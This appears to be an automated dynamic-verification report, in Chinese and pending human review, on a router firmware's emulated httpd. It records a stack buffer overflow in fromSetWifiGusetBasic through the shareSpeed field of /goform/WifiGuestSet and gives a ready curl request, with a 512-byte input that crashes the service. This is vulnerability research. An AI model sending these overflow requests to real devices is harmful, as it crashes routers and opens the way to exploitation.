# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 0 · `fromSetWifiGusetBasic` → strcpy[bof]

- 结论：**动态崩溃**
- 源：websGetVar(shareSpeed) · via `Var` · 端点 `WifiGuestSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `shareSpeed` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（512B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiGuestSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "shareSpeed=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 1 · `fromSetWifiGusetBasic` → printf[bof]

- 结论：**动态未验证**
- 源：websGetVar(shareSpeed) · via `Var` · 端点 `WifiGuestSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `shareSpeed` = `AAAAAAAAAAAAAA…（64B）` | 环境崩溃·未验证 | pre-request failed before the trigger request |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiGuestSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "shareSpeed=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

